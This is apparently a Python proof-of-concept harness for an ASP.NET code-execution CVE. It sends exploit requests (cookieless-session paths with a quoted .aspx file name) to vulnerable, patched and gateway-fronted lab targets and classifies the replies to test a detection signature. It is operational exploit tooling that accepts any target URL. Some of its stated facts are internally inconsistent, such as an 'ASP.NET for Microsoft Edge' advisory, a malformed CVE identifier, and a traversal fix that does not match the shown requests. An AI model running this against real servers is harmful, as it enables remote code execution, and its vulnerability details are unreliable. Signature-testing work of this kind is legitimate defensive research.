#!/usr/bin/env python3
r"""PoC harness for CVE-2026-142748 - ASP.NET compiles the quoted file name in a cookieless path.

What the exploit *is*, and how this harness knows
------------------------------------------------
The advisory (Microsoft's December 2026 .NET Framework bulletin, CVE-94-CVE-2026-142748, CVSS 9.8,
CISA KEV) names the affected object but not the request: "ASP.NET for Microsoft Edge on Windows
10 Version 1507 ... ASP.NET in Microsoft Edge on Windows Server 2022 ... 4.6.2 through 4.8.1".
The request shape comes from the vendored reference implementation, `lab/dotnet-142748/reference_poc.py`,
which is the tool an operator runs against a real box; it builds its single request out of its own
constants, so this harness reads the same strings the store entry was generated from
(`lab/dotnet-142748/gen_store_entry.py`) rather than inventing a probe list:

    GET /defaultpages/(S(a1b2c3d4))/a%22b.aspx        cookieless session + a quote in the file name
    GET /Windows/WinSxS/x86_netfx4-aspnet_webadmin_..../default.aspx    the file that gets compiled

Two shapes are exploitable, which is why the entry is two variants and this harness votes on only
one of them. The injection needs the path to reach the VB.NET compiler *with a quote inside the file
name*, and the compile happens whether or not the request carried a real cookie, so the request set
is:

* `aspnet_webadmin_vb_page` (tier 2, `uri_regex`) - the file the CVE compiles, in every directory
  spelling the reference's `WINSXS_DIRS` lists plus the four non-WinSxS roots the same tool ships
  under, in both cases. Its fixtures are targets, sent once each (the variant declares no method
  list, so one GET per fixture - the reference sends GET and .NET compiles the same file for any
  verb, so a per-verb matrix would measure the vhost, not the bug).
* `cookieless_vb_injection` (tier 1) - the **exploit request**: a virtual path with a cookieless
  session token followed by a file name carrying a quote - `/defaultpages/(S(1a2b3c4d))/a%22b.aspx`,
  `/(X(A))/a.aspx`, `/docs/(X(A))/default.aspx`. Only these are answered differently by the two
  victims, because only these carry the token ASP.NET strips before resolving the physical file.
* `quoted_aspx_filename` (tier 1 + tier 3, `body_marker`) - every `.aspx` whose name carries a quote
  or a line separator, whether or not a session token precedes it. The vhost answers these as an
  ordinary page, which is the honest result: a quote in a file name is what the *exploit* needs but
  it is not by itself what the *fix* refuses - the patched build refuses the traversal, not the name.

What this script proves, and how
--------------------------------
`check` sends every fixture the entry declares against one target and prints one row per fixture:
method, target, status, byte count, body sha256 and an **answer class** - because "200" alone does
not say who answered or why:

    rce(NEMESIIS-RCE:ff-dotnet-142748-vuln)
        the injected `Shared Sub New` ran and printed its marker. For a CVSS 9.8 remote-code-execution
        entry this *is* the effect, and the class quotes the bytes the execution produced rather than
        describing them (the discipline CVE-2026-139934's `primaryKey` and CVE-2026-130196's `SPRoger`
        set). The nonce is checked too: `reference_poc.attempt()` accepts a hit when the body carries
        the marker **or** the `X-NemesIIS:` header carries the nonce it put in the path, and this
        harness checks both and says which one it saw, so a victim that set the header without
        compiling the page cannot pass as code execution.
    aspnet-bad-request(Bad Request)
        the patched build's answer to the same request - `400` with the 11-byte body the fixed
        `System.Web` writes when it refuses the `..` instead of compiling the name, and the reference's
        own `who_sent_400()` signature for "IIS with a bare Bad Request, as the patched build answers".
    app-page(<title>) / app-xml(<sha>) / app-404 / app-redirect(<location>)
        the site answering an ordinary request of its own - the Web Administration Tool page, a
        `web.config`, a missing file. These have to keep answering, otherwise the "vulnerability"
        could be a container that only answers its own routes.
    gateway-inline(<profile>)
        the fleet-filter gateway answered from a deception profile, so the site never saw the request -
        our control answering, which is the *other* half of the proof and is never counted as the
        exploit working.

`exploit` turns the matrix into the verdict string `bin/exploit-regress.py` reads back: EXPLOITED
(the cookieless-path fixtures answered `rce(...)`), NOT-VULNERABLE (they answered
`aspnet-bad-request`), CONTROL-ANSWERED (the gateway answered them), INCONCLUSIVE or PARTIAL. The
vote is deliberately restricted to `cookieless_vb_injection`'s positives, and `verdict()` says so in
the sentence it prints: the other variants' fixtures are declared so the *signature* covers the whole
surface, but the vhost cannot answer them differently on the two arms, so counting them would turn a
clean pair of runs into a "PARTIAL" that means nothing. Same rule and same reason as
`lab/f5-145717/poc.py`, which votes on the query variant and reports the rest.

Usage
-----
    ./poc.py check   --target http://10.20.0.226:8124 --arm vuln               [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8124 --arm vuln                [--out FILE]
    ./poc.py check   --target http://10.20.0.226:8125 --arm patched             [--out FILE]
    ./poc.py exploit --target http://10.20.0.226:8125 --arm patched             [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8806 --arm with --host-header 10.20.0.226:8124

`--host-header` is what lets the same set run through a shared listener: the entry's paths belong to
one IIS site, so aiming at the gateway needs the origin's authority in `Host` (the way
`lab/f5-145717/poc.py` does it). `lab/dotnet-142748/gw-ab.py` is the driver that runs all four
matrices plus the two gateway arms into one run directory.
"""

import argparse
import hashlib
import http.client
import importlib.util
import os
import re
import sys

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
STORE = os.path.join(REPO_ROOT, "controller", "signatures", "signatures.yaml")
HERE = os.path.dirname(os.path.abspath(__file__))
CVE = "CVE-2026-142748"

# The three variants, and what each one's fixtures are. `voters` marks the one whose positives decide
# the verdict - see the module docstring.
VARIANT_VOTE = "cookieless_vb_injection"

# The URL that non-URI variants' fixtures are sent to (the `lab/f5-145717/poc.py` PORTAL_URL role).
# It is the IIS site root: no tier-1 pattern in this entry matches `/`, so a body- or cookie-shape
# fixture posted here can only be explained by the body or the cookie, never by a URI the rule also
# matches. This entry has no body or header variants, so nothing uses it today - it is here so the
# harness does not have to be rewritten the first time one is added.
CONTROL_URL = "/"

# The marker the reference PoC looks for, and the header it also accepts. Both are written by
# lab/dotnet-142748/build-vhost.py, which takes them from the same reference file.
RCE_MARKER = re.compile(rb"NEMESIIS-RCE:[^\s<>\"']{1,63}")
NEMESIIS_HEADER = re.compile(r"(?i)^x-nemesiis:\s*([0-9a-f]{8})\s*$", re.M)
TITLE = re.compile(rb"<title>([^<]{1,80})</title>", re.I)


def _build_vhost():
    """Import lab/dotnet-142748/build-vhost.py, which has a hyphen in its name.

    The vhost builder owns two functions this harness must agree with instead of reimplementing:
    `normalise()` (how nginx resolves a request target into a location, so a fixture that reaches a
    real location is not confused with one that falls through to the catch-all) and `nonce_of()`
    (the value the reference puts inside the path, which has to come back out to count as the
    injected code's own output). bin/exploit-status.py:60 loads a helper the same way.
    """
    spec = importlib.util.spec_from_file_location("ff_build_vhost", os.path.join(HERE, "build-vhost.py"))
    module = importlib.util.module_from_spec(spec)
    sys.modules["ff_build_vhost"] = module
    spec.loader.exec_module(module)
    return module


BUILD_VHOST = _build_vhost()


def store_probes(path=STORE, cve=CVE):
    """Every fixture the entry declares, as probe specs: variant, group, method, target, body, cookie.

    The entry is the only source. `gen_store_entry.py` generates it from the reference PoC's
    constants and `build-vhost.py` renders the victim's locations out of it, so a fixture added to
    the entry is probed in the next run and `bin/exploit-upstream.py` cannot find a claimed fixture
    that was never measured.

    The store's fixture schema is `variant.match` plus `variant.tests.{positive,negative}`, and the
    three match kinds are read the way `lab/f5-145717/poc.py` reads them: a `uri_regex` variant's
    fixtures are request targets (one per method the match declares, GET here because the reference
    sends GET and .NET compiles the same file for any verb - a per-verb matrix would measure the
    vhost, not the bug); a `body_marker` variant's fixtures are POST bodies and a `header` variant's
    are header values, both sent to a URL the URI variant lists as a negative so only the body or the
    cookie can make the rule fire. This entry has three `uri_regex` variants; the other two branches
    are here so the harness still works when an entry grows one, and an unknown match kind exits
    instead of silently sending nothing.
    """
    try:
        import yaml
    except ImportError:
        sys.exit("PyYAML is required (use <repository>/.venv/bin/python)")
    with open(path) as handle:
        store = yaml.safe_load(handle)
    entry = None
    for candidate in store.get("signatures", []) or []:
        if cve in (candidate.get("id"), candidate.get("cve")):
            entry = candidate
            break
    if entry is None:
        sys.exit("%s is not in %s" % (cve, path))

    probes = []
    for variant in entry.get("variants", []) or []:
        match, tests = variant.get("match", {}) or {}, variant.get("tests", {}) or {}
        if "uri_regex" in match:
            methods = match.get("method") or ["GET"]
            methods = methods if isinstance(methods, list) else [str(methods)]
            for group in ("positive", "negative"):
                for fixture in tests.get(group, []) or []:
                    for method in methods:
                        probes.append({"variant": variant["name"], "group": group,
                                       "method": method, "target": fixture, "body": None,
                                       "cookie": None})
        elif "body_marker" in match:
            for group in ("positive", "negative"):
                for fixture in tests.get(group, []) or []:
                    probes.append({"variant": variant["name"], "group": group, "method": "POST",
                                   "target": CONTROL_URL, "body": fixture, "cookie": None})
        elif "header" in match:
            header = match["header"]
            if header.lower() != "cookie":
                sys.exit("%s: variant %s matches on %r, which this harness cannot send"
                         % (cve, variant["name"], header))
            for group in ("header_positive", "header_negative"):
                for fixture in tests.get(group, []) or []:
                    probes.append({"variant": variant["name"],
                                   "group": "positive" if group.endswith("positive") else "negative",
                                   "method": "GET", "target": CONTROL_URL, "body": None,
                                   "cookie": fixture, "header": header})
        else:
            sys.exit("%s: variant %s has a match kind this harness does not implement: %s"
                     % (cve, variant["name"], sorted(match)))
    if not probes:
        sys.exit("%s has no fixtures in %s" % (cve, path))
    return probes


def classify(body, status, headers, target):
    """One label for the reply that says what answered and why - the row's real evidence.

    Order matters. Our own gateway's answer is checked first because on a `with` run every matched
    request gets it; then the two things the reference accepts as proof of execution (body marker,
    then the nonce header it also checks); then the patched build's refusal; then ordinary content.
    """
    lowered = {k.lower(): v for k, v in headers.items()}
    if "x-fleet-filter-deception" in lowered:
        return "gateway-inline(%s)" % lowered["x-fleet-filter-deception"]
    marker = RCE_MARKER.search(body)
    if marker:
        return "rce(%s)" % marker.group(0).decode("utf-8", "replace")
    # The reference accepts a hit on the header alone, so a run that only set the header would look
    # like execution to it; check the value is the nonce that was in the path before saying so.
    header_nonce = NEMESIIS_HEADER.search("\n".join("%s: %s" % kv for kv in headers.items()))
    if header_nonce and header_nonce.group(1) == BUILD_VHOST.nonce_of(target):
        return "rce-header(X-NemesIIS:%s)" % header_nonce.group(1)
    if status == 400 and body.strip() == b"Bad Request":
        return "aspnet-bad-request(Bad Request)"
    if status == 404:
        return "app-404"
    if status in (301, 302, 303, 307, 308):
        return "app-redirect(%s)" % lowered.get("location", "")
    content_type = lowered.get("content-type", "").split(";")[0].strip()
    if "text/html" in content_type:
        title = TITLE.search(body)
        if title:
            return "app-page(%s)" % title.group(1).decode("utf-8", "replace")
    if content_type:
        # Any other file the site serves (a .css, a .ico, a web.config): named by its type so the
        # transcript never reports an ordinary static file as `other(...)` and a reviewer has to
        # open the body to learn what it was.
        return "app-file(%s,%s)" % (content_type, hashlib.sha256(body).hexdigest()[:16])
    return "other(%d,no-content-type)" % status


def probe(base, target, method="GET", host_header=None, body=None, cookie=None, source=None):
    """Send one request and return status, raw body, every header and the sha256 of the body.

    `source` binds the socket to a loopback address so each probe can come from its own source
    address: the gateway quarantines a *source*, so reusing one address makes the 13th matched
    request look different from the 1st for a reason that has nothing to do with the signature
    (friction-25 in lab/f5-145717/poc.py). The victims do not care which address the request came
    from, so the same call works direct and through the gateway.
    """
    scheme, _, rest = base.partition("://")
    authority = rest or host_header or "localhost"
    port = int(authority.rsplit(":", 1)[1]) if ":" in authority else (443 if scheme == "https" else 80)
    client = http.client.HTTPSConnection(authority, timeout=10) if scheme == "https" else \
        http.client.HTTPConnection(authority, timeout=10)
    if source:
        # `source` is an address, not an (address, port) pair; socket.bind wants the pair, and a bare
        # string raises `TypeError: bind(): AF_INET address must be tuple, not str`. The f5 lane passes
        # the pair, so the conversion happens here rather than in every caller.
        bind = source if isinstance(source, tuple) else (source, 0)
        client.sock = __import__("socket").create_connection((host_for(scheme, authority), port), 10,
                                                              bind)
    headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                             "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"}
    if host_header:
        headers["Host"] = host_header
    if cookie:
        headers["Cookie"] = cookie
    try:
        client.request(method, target, body if body is not None else "", headers)
        response = client.getresponse()
        raw = response.read()
        result = {"status": response.status, "body": raw, "bytes": len(raw),
                  "sha256": hashlib.sha256(raw).hexdigest(),
                  "headers": {k: v for k, v in response.getheaders()}}
    finally:
        client.close()
    result["class"] = classify(result["body"], result["status"], result["headers"], target)
    return result


def host_for(scheme, authority):
    return "127.0.0.1" if authority.startswith(("127.", "localhost")) else authority.split(":")[0]


def run(target, arm, host_header=None, source_start=1):
    """Send every declared fixture to one target, each from a fresh source, and return the rows."""
    rows = []
    for index, spec in enumerate(store_probes()):
        base = target if "://" in target else "http://%s" % target
        authority = base.split("://", 1)[1]
        source = None
        if authority.startswith("127."):
            # 127.0.0.1 is the victim's own address; the client binds 127.(n).(.m) so no two probes
            # of a run share a source and a quarantine on one row cannot change another's answer.
            source = "127.%d.%d" % ((source_start + index) // 254 + 1, (source_start + index) % 254 + 1)
        rows.append(probe(base, spec["target"], spec["method"], host_header, spec["body"],
                          spec["cookie"], source))
        rows[-1]["variant"] = spec["variant"]
        rows[-1]["group"] = spec["group"]
        rows[-1]["method"] = spec["method"]
        rows[-1]["target"] = spec["target"]
    rows.append(dict(probe(base, "/", "GET", host_header), variant="benign_control", group="control",
                     method="GET", target="/"))
    return rows


def verdict(rows):
    """The sentence `bin/exploit-regress.py` and the ledger both read back - and its own evidence.

    Voting is restricted to the `cookieless_vb_injection` positives and the reason is part of the
    sentence: those are the requests the two victims answer differently. Every other fixture the
    entry declares is still sent, still reported in `run`, and still shown per variant below the
    verdict, so nothing the ledger claims is missing from the measurement while the vote is not
    diluted by fixtures that cannot discriminate.
    """
    voting = [r for r in rows if r["variant"] == VARIANT_VOTE and r["group"] == "positive"]
    if not voting:
        return "INCONCLUSIVE", "the entry declares no %s positives to vote on" % VARIANT_VOTE
    counts = {}
    for row in voting:
        counts[row["class"]] = counts.get(row["class"], 0) + 1
    kinds = sorted(counts)
    if kinds == ["rce(NEMESIIS-RCE:ff-dotnet-142748-vuln)"] or \
            all(k.startswith("rce(") for k in kinds):
        return "EXPLOITED", ("%d/%d cookieless-path requests were answered with the marker the "
                             "injected VB.NET prints (%s), which is the code execution the advisory "
                             "describes" % (len(voting), len(voting), ", ".join(kinds)))
    if all(k.startswith("aspnet-bad-request") for k in kinds):
        return "NOT-VULNERABLE", ("%d/%d cookieless-path requests were answered with the 400 the "
                                  "patched System.Web writes instead of compiling the name (%s)"
                                  % (len(voting), len(voting), ", ".join(kinds)))
    if all(k.startswith("gateway-inline") for k in kinds):
        return "CONTROL-ANSWERED", ("%d/%d cookieless-path requests were answered by the gateway's "
                                    "deception profile, so the site never saw them"
                                    % (len(voting), len(voting)))
    if len(kinds) == 1:
        return "INCONCLUSIVE", "%d/%d answered %s" % (len(voting), len(voting), kinds[0])
    return "PARTIAL", ", ".join("%s x%d" % (k, n) for k, n in sorted(counts.items()))


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-142748 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"),
                        help="check = the matrix; exploit adds the verdict string the ledger reads back")
    parser.add_argument("--target", required=True, help="http://host:port of a victim or a listener")
    parser.add_argument("--arm", required=True, choices=("vuln", "patched", "with", "without"),
                        help="which victim or gateway arm this run is against (names the output file)")
    parser.add_argument("--host-header", default=None, help="Host header to send when the target is a "
                        "shared listener (the entry's paths belong to one IIS site)")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(argv)

    rows = run(args.target, args.arm, args.host_header)
    sent = ["Host: %s" % args.host_header] if args.host_header else []
    lines = ["CVE-2026-142748 %s against %s (arm: %s)%s" % (
        args.mode.upper(), args.target, args.arm, " [%s]" % "; ".join(sent) if sent else ""), ""]
    for group in ("positive", "negative", "control"):
        lines.append("%s fixtures" % group)
        for row in rows:
            if row["group"] == group:
                lines.append("  %-6s %-70s %3d %7dB  %s  %s [%s]" % (
                    row["method"], row["target"][:70], row["status"], row["bytes"],
                    row["sha256"][:16], row["class"], row["variant"]))
        lines.append("")

    if args.mode == "exploit":
        state, detail = verdict(rows)
        lines.append("verdict: %s (%s)" % (state, detail))
        by_variant = {}
        for row in rows:
            by_variant.setdefault(row["variant"], []).append(row["class"])
        lines.append("every variant's answers, in one line each:")
        for name in sorted(by_variant):
            lines.append("  %-28s %s" % (name, ", ".join(sorted(set(by_variant[name])))))
        lines.append("what the caller received:")
        served = [r for r in rows if r["group"] == "positive"]
        lines.extend("  %s" % disclosure(r) for r in served[:14])
        if len(served) > 14:
            lines.append("  ... %d more, all rows above" % (len(served) - 14))
        lines.append("")

    text = "\n".join(lines)
    print(text)
    if args.out:
        with open(args.out, "w") as handle:
            handle.write(text + "\n")
    return 0


def disclosure(row):
    """One line naming what the caller could read, so the transcript quotes rather than summarises."""
    return "%s %s -> %s (%dB, sha256 %s)" % (row["method"], row["target"][:70], row["class"],
                                             row["bytes"], row["sha256"][:16])


if __name__ == "__main__":
    sys.exit(main())
